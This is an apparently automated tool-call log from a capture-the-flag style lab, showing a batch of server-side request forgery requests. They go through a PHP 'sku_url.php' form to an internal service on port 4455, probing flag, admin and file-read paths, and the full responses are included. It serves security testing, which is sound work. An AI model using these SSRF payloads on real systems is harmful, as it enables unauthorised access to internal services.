# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-4
- **Identifier**: ssrf_4455_path_enum
- **Call ID**: 3JWbcybFHdzoKKS8EZ95ZPPtYab

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 7
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A4455%2F
    http%3A%2F%2F127.0.0.1%3A4455%2Fflag
    http%3A%2F%2F127.0.0.1%3A4455%2Fflag.txt
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku
    http%3A%2F%2F127.0.0.1%3A4455%2Fapi%2Fsku
    http%3A%2F%2F127.0.0.1%3A4455%2Fread%3Ffile%3D%2Fflag
    http%3A%2F%2F127.0.0.1%3A4455%2Fadmin
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 7, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/7] http%3A%2F%2F127.0.0.1%3A4455%2Fflag -> Status: 200, Size: 778 bytes
[info] [7/7] http%3A%2F%2F127.0.0.1%3A4455%2Fadmin -> Status: 200, Size: 780 bytes
[info] [1/7] http%3A%2F%2F127.0.0.1%3A4455%2F -> Status: 200, Size: 1139 bytes
[info] [3/7] http%3A%2F%2F127.0.0.1%3A4455%2Fflag.txt -> Status: 200, Size: 786 bytes
[info] [4/7] http%3A%2F%2F127.0.0.1%3A4455%2Fsku -> Status: 200, Size: 776 bytes
[info] [6/7] http%3A%2F%2F127.0.0.1%3A4455%2Fread%3Ffile%3D%2Fflag -> Status: 200, Size: 800 bytes
[info] [5/7] http%3A%2F%2F127.0.0.1%3A4455%2Fapi%2Fsku -> Status: 200, Size: 784 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2535569274.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #2 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fflag
Status: 200
Size: 778 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 778

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/flag): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/flag" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #7 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fadmin
Status: 200
Size: 780 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 780

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/admin): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/admin" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2F
Status: 200
Size: 1139 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1139

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fflag.txt
Status: 200
Size: 786 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 786

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/flag.txt): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/flag.txt" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #4 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku
Status: 200
Size: 776 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 776

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/sku): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #6 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fread%3Ffile%3D%2Fflag
Status: 200
Size: 800 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 800

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/read?file=/flag): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/read?file=/flag" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #5 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fapi%2Fsku
Status: 200
Size: 784 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:04:15 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 784

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/api/sku): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/api/sku" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      http%3A%2F%2F127.0.0.1%3A4455%2Fflag               200      778       
[info] 7      http%3A%2F%2F127.0.0.1%3A4455%2Fadmin              200      780       
[info] 1      http%3A%2F%2F127.0.0.1%3A4455%2F                   200      1139      
[info] 3      http%3A%2F%2F127.0.0.1%3A4455%2Fflag.txt           200      786       
[info] 4      http%3A%2F%2F127.0.0.1%3A4455%2Fsku                200      776       
[info] 6      http%3A%2F%2F127.0.0.1%3A4455%2Fread%3Ffile%3...   200      800       
[info] 5      http%3A%2F%2F127.0.0.1%3A4455%2Fapi%2Fsku          200      784       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
